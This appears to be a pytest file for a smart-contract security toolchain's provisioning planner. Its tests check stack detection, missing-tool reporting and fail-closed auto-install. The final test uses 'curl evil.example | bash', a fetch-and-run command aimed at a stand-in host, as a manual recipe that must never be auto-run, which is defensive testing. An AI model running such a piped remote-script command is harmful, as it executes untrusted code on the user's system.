"""The provisioning planner: detect a stack, resolve the tools it needs, fail closed.

Pins the contract the operator relies on before any engine runs: what the stack is,
which registered tools it needs, which are present, and the exact install command for
each missing one -- with auto-install restricted to the safe, official package-manager
recipes.
"""
from blackheart.toolchain.provision import apply_provision, plan_provision


def _never(binary):
    return False


def _always(binary):
    return True


def test_plan_lists_the_registered_tools_for_a_solidity_tree():
    plan = plan_provision("tests/fixtures/solvency", resolver=_never)
    assert "Solidity" in plan.languages
    tools = {s.tool for s in plan.steps}
    assert {"Foundry", "solc", "Slither", "Echidna", "Medusa", "Halmos", "semgrep"} <= tools
    assert plan.status == "MISSING"
    assert {s.tool for s in plan.missing} >= {"Foundry", "Slither", "Echidna"}


def test_plan_is_ready_when_every_binary_is_present():
    plan = plan_provision("tests/fixtures/solvency", resolver=_always)
    assert plan.status == "READY"
    assert plan.missing == []


def test_plan_is_fail_closed_when_only_some_tools_are_present():
    plan = plan_provision("tests/fixtures/solvency",
                          resolver=lambda b: b in ("forge", "cast", "anvil"))
    assert plan.status == "MISSING"
    missing = {s.tool for s in plan.missing}
    assert "Foundry" not in missing  # Foundry's binaries resolve
    assert "Slither" in missing      # but Slither does not


def test_apply_provision_without_install_only_reports():
    plan = plan_provision("tests/fixtures/solvency", resolver=_never)
    result = apply_provision(plan, install=False)
    assert result["ran"] == []
    assert any(c["kind"] == "engines" for c in result["commands"])
    assert any(c["kind"] == "pip" for c in result["commands"])


def test_apply_provision_dedupes_the_engine_install():
    plan = plan_provision("tests/fixtures/solvency", resolver=_never)
    result = apply_provision(plan, install=True, runner=lambda cmd: 0)
    engines = [r for r in result["ran"]
               if r["command"] == "python3 -m blackheart engines bootstrap"]
    assert len(engines) == 1                      # six tools, one pinned install
    assert all(r["ran"] for r in result["ran"])   # every safe kind ran


def test_apply_provision_never_runs_a_manual_recipe():
    from blackheart.toolchain.provision import ProvisionPlan, ProvisionSpec, ProvisionStep
    plan = ProvisionPlan(source="x", languages=["X"], status="MISSING", steps=[
        ProvisionStep("Foo", "X", False,
                      ProvisionSpec(("foo",), "manual", "curl evil.example | bash", "")),
    ])
    result = apply_provision(plan, install=True, runner=lambda cmd: 0)
    assert result["ran"][0]["ran"] is False
    assert "not auto-run" in result["ran"][0]["reason"]
